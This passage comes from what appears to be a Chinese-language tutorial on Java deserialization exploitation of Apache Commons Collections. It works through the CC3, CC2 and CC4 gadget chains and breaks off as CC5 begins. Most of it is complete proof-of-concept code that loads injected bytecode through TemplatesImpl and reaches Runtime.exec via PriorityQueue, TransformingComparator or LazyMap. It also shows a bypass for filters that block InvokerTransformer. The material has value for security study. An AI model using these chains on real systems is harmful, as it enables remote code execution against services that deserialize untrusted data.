            throw new TransformerConfigurationException(err.toString());
        }
    }
    catch (ClassFormatError e) {
        ErrorMsg err = new ErrorMsg(ErrorMsg.TRANSLET_CLASS_ERR, _name);
        throw new TransformerConfigurationException(err.toString());
    }
    catch (LinkageError e) {
        ErrorMsg err = new ErrorMsg(ErrorMsg.TRANSLET_OBJECT_ERR, _name);
        throw new TransformerConfigurationException(err.toString());
    }
}
```

首先检查字节码_bytecodes是否为空，然后创建了一个TransletClassLoader，随后是最关键的一步，**循环加载字节码，使用TransletClassLoader的defineClass方法将字节码定义为类，并且存储在_class数组中**，最后就是一些检查和异常处理了。

这个类是private，也就意味着我们还需要往后去寻找，这里能够完成定义的操作了。继续跟进。

![img](./images/51.webp)

可以发现有三个，并且有一个还是public。

```java
private synchronized Class[] getTransletClasses() {
    try {
        if (_class == null) defineTransletClasses();
    }
    catch (TransformerConfigurationException e) {
        // Falls through
    }
    return _class;
}
public synchronized int getTransletIndex() {
    try {
        if (_class == null) defineTransletClasses();
    }
    catch (TransformerConfigurationException e) {
        // Falls through
    }
    return _transletIndex;
}
private Translet getTransletInstance()
    throws TransformerConfigurationException {
    try {
        if (_name == null) return null;

        if (_class == null) defineTransletClasses();

        // The translet needs to keep a reference to all its auxiliary
        // class to prevent the GC from collecting them
        AbstractTranslet translet = (AbstractTranslet) _class[_transletIndex].newInstance();
        translet.postInitialization();
        translet.setTemplates(this);
        translet.setServicesMechnism(_useServicesMechanism);
        translet.setAllowedProtocols(_accessExternalStylesheet);
        if (_auxClasses != null) {
            translet.setAuxiliaryClasses(_auxClasses);
        }

        return translet;
    }
    catch (InstantiationException e) {
        ErrorMsg err = new ErrorMsg(ErrorMsg.TRANSLET_OBJECT_ERR, _name);
        throw new TransformerConfigurationException(err.toString());
    }
    catch (IllegalAccessException e) {
        ErrorMsg err = new ErrorMsg(ErrorMsg.TRANSLET_OBJECT_ERR, _name);
        throw new TransformerConfigurationException(err.toString());
    }
}
```

但是可以发现在getTransletInstance中，对加载进来的字节码进行了实例化，其实根据名称来看也能够判断他们三个的用法。

```java
_class[_transletIndex].newInstance()
```

进行了实例化，但还是之前的问题，他是private，我们需要继续找。

![img](./images/52.webp)

只有一处地方用到了，巧的是它是public。

```java
public synchronized Transformer newTransformer()
    throws TransformerConfigurationException
{
    TransformerImpl transformer;

    transformer = new TransformerImpl(getTransletInstance(), _outputProperties,
        _indentNumber, _tfactory);

    if (_uriResolver != null) {
        transformer.setURIResolver(_uriResolver);
    }

    if (_tfactory.getFeature(XMLConstants.FEATURE_SECURE_PROCESSING)) {
        transformer.setSecureProcessing(true);
    }
    return transformer;
}
```

这样我们整体的调用链就出来了：

```
TemplatesImpl#newTransformer() ->
TemplatesImpl#getTransletInstance() ->
TemplatesImpl#defineTransletClasses() ->
TransletClassLoader#defineClass()
```

流程出来了我们还需要保证每一步的正常进行。

由于基本上是私有属性，我们先来写一个类通过反射去修改私有属性的值。

```
public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
    Field field = obj.getClass().getDeclaredField(fieldName);
    field.setAccessible(true);
    field.set(obj, value);
}
```

首先看newTransformer。

![img](./images/53.webp)

没有什么需要设置的，随后到达getTransletInstance。

![img](./images/54.webp)

只要_name不等于null就行了，不然会return到达不了实例化的地方，接着再看defineTransletClasses。

![img](./images/55.webp)

首先是_bytecodes不能为null，这里我们肯定会传入字节码的，不用担心这个地方。

![img](./images/56.webp)

然后需要能够正确的创建出TransletClassLoader，这里就需要我们的_tfactory具有

getExternalExtensionsMap这个方法，我们跟进去发现是来自一个叫TransformerFactoryImpl的类，我们让_tfactory成为它的子类就行了。

![img](./images/57.webp)

还有一个判断是判断加载类的父类是否为ABSTRACT_TRANSLET(com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet)

理清楚之后我们就可以构造poc了。

首先来修改一下，我们之前写的exp.java。

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public class exp extends AbstractTranslet {
    public exp() throws Exception {
        Runtime.getRuntime().exec("calc");
    }

    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {
    }

    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {
    }
}
```

然后构造poc：

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import java.lang.reflect.Field;
import java.util.Base64;

public class TemplatesImplDemo {
    public static void main(String[] args) throws Exception{
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
        obj.newTransformer();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

然后就可以成功弹计算器了。

我们接着就可以去替代前面的cc1和cc6了，直接给出poc，就是将前面的链式调用的方法改为了newTransformer。

### cc1 + TemplatesImpl

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class cc3 {
    public static void main(String[] args) throws Exception {

        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        Transformer[] Transformers = new Transformer[]{new ConstantTransformer(obj),new InvokerTransformer("newTransformer",null,null)};
        ChainedTransformer chainedTransformer = new ChainedTransformer(Transformers);

        HashMap<Object,Object> map=new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap= TransformedMap.decorate(map,null,chainedTransformer);
        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor=c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        Object o=constructor.newInstance(Target.class,transformedmap);
        serialize(o);
        unserialize("ser.bin");
    }

    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

### cc6 + TemplatesImpl

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class cc3_1 {
    public static void main(String[] args) throws Exception {
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        Transformer[] Transformers = new Transformer[]{new ConstantTransformer(obj),new InvokerTransformer("newTransformer",null,null)};
        ChainedTransformer chainedTransformer = new ChainedTransformer(Transformers);

        HashMap<Object,Object> map=new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap = LazyMap.decorate(map,new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(transformedmap,"a");
        HashMap<Object,Integer> hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,1);
        Class lazyMapClass = LazyMap.class;
        Field factoryField = lazyMapClass.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(transformedmap,chainedTransformer);
        transformedmap.remove("a");
        serialize(hashMap);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

拼接一下就行了。

### 过滤问题

但现在很多过滤器都会过滤掉InvokerTransformer，这样之前的链子就打不通了，所以需要找个类来代替它。

我们先来了解两个类InstantiateTransformer与TrAXFilter。

InstantiateTransformer是cc库中一个Transform的实现，它通过反射创建一个新的实例对象。

```java
public Object transform(Object input) {
    try {
        if (input instanceof Class == false) {
            throw new FunctorException(
                "InstantiateTransformer: Input object was not an instanceof Class, it was a "
                    + (input == null ? "null object" : input.getClass().getName()));
        }
        Constructor con = ((Class) input).getConstructor(iParamTypes);
        return con.newInstance(iArgs);

    } catch (NoSuchMethodException ex) {
        throw new FunctorException("InstantiateTransformer: The constructor must exist and be public ");
    } catch (InstantiationException ex) {
        throw new FunctorException("InstantiateTransformer: InstantiationException", ex);
    } catch (IllegalAccessException ex) {
        throw new FunctorException("InstantiateTransformer: Constructor must be public", ex);
    } catch (InvocationTargetException ex) {
        throw new FunctorException("InstantiateTransformer: Constructor threw an exception", ex);
    }
}
```

核心是transform方法，会去使用反射实例化一个对象并且返回。

我们再看看TrAXFilter类。

TrAXFilter 类继承自 XMLFilterImpl，它是一个 SAX（Simple API for XML）过滤器，用于在 XML 解析的过程中 应用 XSLT 变换。这个类的主要作用是使用 Templates 对象来 对解析的 XML 数据进行转换，然后将转换后的数据传递给 ContentHandler 进行处理。

```java
public TrAXFilter(Templates templates)  throws
    TransformerConfigurationException
{
    _templates = templates;
    _transformer = (TransformerImpl) templates.newTransformer();
    _transformerHandler = new TransformerHandlerImpl(_transformer);
    _useServicesMechanism = _transformer.useServicesMechnism();
}
```

核心是在它的构造器，可以看到这里面有一个我们熟悉的方法，也就是newTransformer，并且这个templates我们是可控的。

也就是说我们可以通过InstantiateTransformer类的transform实例化出TrAXFilter从而去触发newTransform，也就绕过了InvokerTransformer被过滤的限制。

```java
Transformer[] Transformers = new Transformer[]{
    new ConstantTransformer(TrAXFilter.class),
    new InstantiateTransformer(new Class[] { Templates.class }, new Object[] { obj })
 };
```

也就是从一个任意方法触发特定的newTransformer方法演变成了一条特定的链子去触发newTransformer。

最后完整的poc：

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class cc3_2 {
    public static void main(String[] args) throws Exception {
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[] { Templates.class }, new Object[] { obj })
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(Transformers);

        HashMap<Object,Object> map=new HashMap<>();
        map.put("value","a");
        Map<Object,Object> transformedmap = LazyMap.decorate(map,new ConstantTransformer(1));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(transformedmap,"a");
        HashMap<Object,Integer> hashMap = new HashMap<>();
        hashMap.put(tiedMapEntry,1);
        Class lazyMapClass = LazyMap.class;
        Field factoryField = lazyMapClass.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(transformedmap,chainedTransformer);
        transformedmap.remove("a");
        serialize(hashMap);
        unserialize("ser.bin");
    }

    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

Gadget chain：

```
AnnotationInvocationHandler.readobject->(proxy)lazyMap.entrySet
->AnnotationInvocationHandler.invoke->lazyMap.get
->ChainedTransformer.transform->ConstantTransformer.transform
->InstantiateTransformer.transform->TrAXFilter(构造方法)
->TemplatesImpl.newTransformer->TemplatesImpl.getTransletInstance
->TemplatesImpl.defineTransletClasses
->(动态创建的类)cc2.newInstance()->Runtime.exec()
```

## CC2链

### 前置

这里的环境有所不同，用到的是cc4，是因为我们这里用到了一个叫TransformingComparator的类，它在3.1-3.2.1版本中并没有去实现Serializable接口，也就是说这是不可以被序列化的。所以在利用链上就不能使用他去构造。

![img](./images/58.webp)

jdk8u65

到这可能会有疑问，前面的cc链是否可以采用cc4。

前面学习的cc链都是基于commons-collections:commons-collections的3.1-3.2.1这几个版本的，但后面有了新的分支org.apache.commons:commons-collections4的4.0版本。

可以发现groupId和artifactId都发生了改变，也就是形成了两个分支。这是因为commons-collections4不是用来替换commons-collections的一个新版本，而是修复旧的commons-collections的⼀些架构和API设计上的问题的一个拓展。

两者的命名空间并不冲突，都可以放在同一个项目中，所以我们只要将之前的collections后面加上一个4就好了。

```java
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;
import org.apache.commons.collections4.map.TransformedMap;
```

然后我们再次观察代码，会发现LazyMap的decorate爆红了。

![img](https://mashiro726.github.io/Java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC%E9%93%BE.assets/1741330005726-e9a5dadf-1b2c-45c1-8fc9-04ad011de279.png)

这是由于在cc4中LazyMap的decorate方法被删掉了，但是有一个替代的方法。

```java
public static <V, K> LazyMap<K, V> lazyMap(final Map<K, V> map, final Transformer<? super K, ? extends V> factory) {
    return new LazyMap<K,V>(map, factory);
}
```

其实差不多，我们直接将decorate换成这个方法就可以继续运行了，TransformedMap其实也是一样的，改成transformedMap就好了。

```java
public static <K, V> TransformedMap<K, V> transformedMap(final Map<K, V> map,
        final Transformer<? super K, ? extends K> keyTransformer,
        final Transformer<? super V, ? extends V> valueTransformer) {
    final TransformedMap<K, V> decorated = new TransformedMap<K, V>(map, keyTransformer, valueTransformer);
    if (map.size() > 0) {
        final Map<K, V> transformed = decorated.transformMap(map);
        decorated.clear();
        decorated.decorated().putAll(transformed);  // avoids double transformation
    }
    return decorated;
}
```

然后我们之前的链子就可以正常的触发了。

我们再来了解一下前面说的那个TransformingComparator类，它其实是和CC1中的ChainedTransformer类似。作用是在比较两个对象之前，先对它们进行某种转换，然后再使用内部的 Comparator 进行比较。

我们主要来看它的compare方法。

```
public int compare(final I obj1, final I obj2) {
    final O value1 = this.transformer.transform(obj1);
    final O value2 = this.transformer.transform(obj2);
    return this.decorated.compare(value1, value2);
}
```

这里调用transformer的transform方法，并且这个方法还是一个public的方法。

还有一个PriorityQueue类我们也要了解。它是一个 基于堆（heap） 的优先队列，默认情况下是最小堆（即每次取出元素时，都是当前队列中的最小值）。

它的部分构造方法：

```java
PriorityQueue()
// 使用默认的初始容量（11）创建一个 PriorityQueue，并根据其自然顺序对元素进行排序。
PriorityQueue(int initialCapacity)
// 使用指定的初始容量创建一个 PriorityQueue，并根据其自然顺序对元素进行排序。
```

常见方法：

```java
add(E e)           			// 将指定的元素插入此优先级队列
clear()            			// 从此优先级队列中移除所有元素。
comparator()       			// 返回用来对此队列中的元素进行排序的比较器；如果此队列根据其元素的自然顺序进行排序，则返回 null
contains(Object o)          // 如果此队列包含指定的元素，则返回 true。
iterator()           		// 返回在此队列中的元素上进行迭代的迭代器。
offer(E e)           		// 将指定的元素插入此优先级队列
peek()           			// 获取但不移除此队列的头；如果此队列为空，则返回 null。
poll()           			// 获取并移除此队列的头，如果此队列为空，则返回 null。
remove(Object o)           	// 从此队列中移除指定元素的单个实例（如果存在）。
size()           			// 返回此 collection 中的元素数。
toArray()          			// 返回一个包含此队列所有元素的数组。
```

代码示例：

```java
public static void main(String[] args) {
    PriorityQueue priorityQueue = new PriorityQueue(2);
    priorityQueue.add(2);
    priorityQueue.add(1);
    System.out.println(priorityQueue.poll());
    System.out.println(priorityQueue.poll());
}

###
1
2
```

然后是它的readObject我们需要关注一下。

```
private void readObject(java.io.ObjectInputStream s)
    throws java.io.IOException, ClassNotFoundException {
    s.defaultReadObject();

    s.readInt();

    queue = new Object[size];

    for (int i = 0; i < size; i++)
        queue[i] = s.readObject();

    heapify();
}
```

```
1.读取基本字段
调用 s.defaultReadObject();，恢复 PriorityQueue 的 size（元素个数） 和 comparator（比较器）（非 transient 字段）。
读取一个 int（旧版遗留，不使用）。
2.恢复元素数组
由于 queue 数组是 transient，不会被默认序列化，需要手动创建新的 queue 数组，长度为 size。
3.填充元素
使用 for 循环，从输入流 s 逐个读取 size 个对象，并存入 queue 数组。
4.重建堆
调用 heapify(); 方法，重新调整 queue 数组，使其满足最小堆性质。
```

最后给出该链子的Gadget chain：

```
ObjectInputStream.readObject()
  PriorityQueue.readObject()
    PriorityQueue.heapify()
      PriorityQueue.siftDown()
        PriorityQueue.siftDownUsingComparator()
          TransformingComparator.compare()
            InvokerTransformer.transform()
              Method.invoke()
                Runtime.exec()
```

### 分析

其实后面是差不多的，只不过我们直接去用InvokerTransform去触发了，而不再是写一个ChainedTransformer，用到的还是TemplatesImpl加载类。

```
String encoded = GenerateClassBase.getEncodedClass();
byte[] code = Base64.getDecoder().decode(encoded);
TemplatesImpl obj = new TemplatesImpl();
setFieldValue(obj, "_bytecodes", new byte[][] {code});
setFieldValue(obj, "_name", "Mash1r0");
setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

InvokerTransformer transformer = new InvokerTransformer("newTransformer",new Class[]{},new Object[]{});
```

前面说过了有一个类是类似于ChainedTransformer的。

我们可以利用TransformingComparator的compare方法去触发传入对象的transform。

```
TransformingComparator comparator = new TransformingComparator(transformer);
```

接下来我们就需要跟进去看看谁调用了compare这个方法。

![img](./images/59.webp)

在PriorityQueue有两个方法中调用了该方法，我们都可以跟进去找，但是会发现siftDownUsingComparator会走到我们需要的readObject。

![img](./images/60.webp)

继续往下找。

![img](./images/61.webp)

找到siftDown，继续找。

![img](./images/62.webp)

这时候其实就已经确定了是能够走到readObject的，我们前面分析了readObject，它会调用heapify函数。

然后我们还需要确保每一步的正确进行。

![img](./images/63.webp)

在readObject里面没有判断的操作，一定会走到heapify，直接往后走。

![img](./images/64.webp)

这里的queue是我们的队列成员，我们要将前面TemplatesImpl实例化的obj传进来。

这里虽然没有if去做判断，但是有一个for的判断，如果没有调用到我们需要的siftDown就已经退出，我们就达不到目的，所以我们要看看这个size的操作。

![img](./images/65.webp)

在这段代码中，size 是 当前对象（this） 的堆的大小，也就是当前堆的元素数量。

然后无符号右移1位，整数向右移动 1 位，不保留符号位，所以我们至少是需要2位才能有有效的i，并且此时i为0，我们只能siftDown触发queue[0]，也就是第一个队列成员。

![img](./images/66.webp)

这里做了一个判断，我们是要进if的，判断了comparator是否为空，我们可以看看这个变量是怎么来的。

![img](./images/67.webp)

![img](./images/68.webp)

是在我们实例化的时候构造的，我们这里会传入前面TransformingComparator生成的comparator，所以肯定不会为null，我们继续往后走。

![img](./images/69.webp)

在这段代码中，comparator的compare方法其实是一定会调用的。

继续往后走。

![img](./images/70.webp)

到了compare方法，也是没有判断，会去触发transform函数。

最后就是InvokerTransformer的transform去触发了。

![img](./images/71.webp)

可以看到最后返回了一个method.invoke，也就是我们反射调用我们传进去对象的方法，iArgs是一系列参数，也就是触发了newTransformer，后面就是TemplatesImpl加载任意类了。

然后我们就可以来构造poc了，前面已经到了生成comparator，由于PriorityQueue构造器是public，我们直接传进去。

```java
PriorityQueue queue = new PriorityQueue(comparator);
```

#### 反射修改值

然后把我们的恶意对象obj放在队列的第一个成员，并且需要满足size至少大于2，我们先来尝试用反射去修改这两个值。

是可以成功的，poc如下：

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.util.Base64;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class cc2 {
    public static void main(String[] args) throws Exception {
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        InvokerTransformer transformer = new InvokerTransformer("newTransformer",new Class[]{},new Object[]{});
        TransformingComparator comparator = new TransformingComparator(transformer);
        PriorityQueue queue = new PriorityQueue(comparator);
        setFieldValue(queue,"size",2);
        setFieldValue(queue,"queue",new Object[]{obj,1});
        serialize(queue);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

我们利用反射修改了size为2，然后传入了queue数组进去，前面分析过了第0个要为obj对象。

#### add添加值

看了很多师傅的wp都用了这个，其实还是用的反射，不过可以了解一下这是为什么。

用add的方式进行进行触发，但是这里我们需要来看看我们之前分析过的东西。

当时我们在寻找compare的时候还有一个siftUpUsingComparator类，虽然走到最后是不能到readObject，但是它也有一些有趣的地方。

![img](./images/72.webp)

继续跟进。

![img](./images/73.webp)

与Down类似的判断，继续跟进。

![img](./images/74.webp)

发现两个，我们这里去看offer。

![img](./images/75.webp)

再继续往后走。

![img](./images/76.webp)

就会发现到我们的add了，前面也说过常用方法，它能够用来添加队列成员，但是经过我们的分析，它是能够直接去触发我们的命令执行的。

也就是我们在add之前不能传入恶意对象这些，会导致命令的提前触发，需要在add后面利用反射对queue里面的属性进行修改，有点多此一举的感觉。

完整poc如下：

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.util.Base64;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class cc2 {
    public static void main(String[] args) throws Exception {
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        InvokerTransformer transformer = new InvokerTransformer("newTransformer",new Class[]{},new Object[]{});
        TransformingComparator comparator = new TransformingComparator(transformer);
        PriorityQueue queue = new PriorityQueue(2);
//        setFieldValue(queue,"size",2);
//        setFieldValue(queue,"queue",new Object[]{obj,1});
        queue.add(1);
        queue.add(1);
        setFieldValue(queue,"comparator",comparator);
        setFieldValue(queue,"queue",new Object[]{obj,1});
        serialize(queue);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

## CC4链

### 环境

jdk8u65，cc4

### 分析

前面已经分析过了cc2链和cc3链，这个其实就是结合了一下。利用PriorityQueue和TransformingComparator去触发TemplatesImpl加载任意类。

Gadget Chain：

```
getTransletInstancePriorityQueue.readObject->
PriorityQueue.heapify->
PriorityQueue.siftDown->
PriorityQueue.siftDownUsingComparator->
TransformingComparator.compare->
ChainedTransformer.transform->
TrAXFilter(构造方法)->
TemplatesImpl.newTransformer->
TemplatesImpl.getTransletInstance->
TemplatesImpl.defineTransletClasses->
(动态创建的类)cc4.newInstance()->
Runtime.exec()
```

还是利用cc2一直调用到transformer的地方，不过这里的transformer换成了之前cc3里面的chainedtransformer。

所以我们只需要做一个替换就行了。

### Poc

直接贴poc：

```java
package org.mashiro;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;

import javax.xml.transform.Templates;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.PriorityQueue;

public class cc4 {
    public static void main(String[] args) throws Exception {
        String encoded = GenerateClassBase.getEncodedClass();
        byte[] code = Base64.getDecoder().decode(encoded);
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][] {code});
        setFieldValue(obj, "_name", "Mash1r0");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());

        Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[] { Templates.class }, new Object[] { obj })
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(Transformers);

        TransformingComparator comparator = new TransformingComparator(chainedTransformer);
        PriorityQueue queue = new PriorityQueue(comparator);
        setFieldValue(queue,"size",2);
        setFieldValue(queue,"queue",new Object[]{obj,1});
        serialize(queue);
        unserialize("ser.bin");
    }
    public static void serialize(Object object) throws Exception{
        ObjectOutputStream oos=new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(object);
    }

    public static void unserialize(String filename) throws Exception{
        ObjectInputStream objectInputStream=new ObjectInputStream(new FileInputStream(filename));
        objectInputStream.readObject();
    }

    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

## CC5链

### 前置

环境：jdk8u65、cc4

这条链还是与cc1有点关系，不过用到了一个新的类BadAttributeValueExpException。它是 Java javax.management包中的一个异常类，它主要用于 JMX（Java Management Extensions）框架中。

![img](./images/77.webp)

在ysoserial里面有一句话说需要没有security manager。

SecurityManager（安全管理器）是 Java 提供的一种安全机制，用于限制 Java 应用程序的操作权限，防止恶意代码执行危险操作，默认情况下是关闭状态。

Gadget Chain：

```
Gadget chain:
      ObjectInputStream.readObject()
          BadAttributeValueExpException.readObject()
              TiedMapEntry.toString()
                  LazyMap.get()
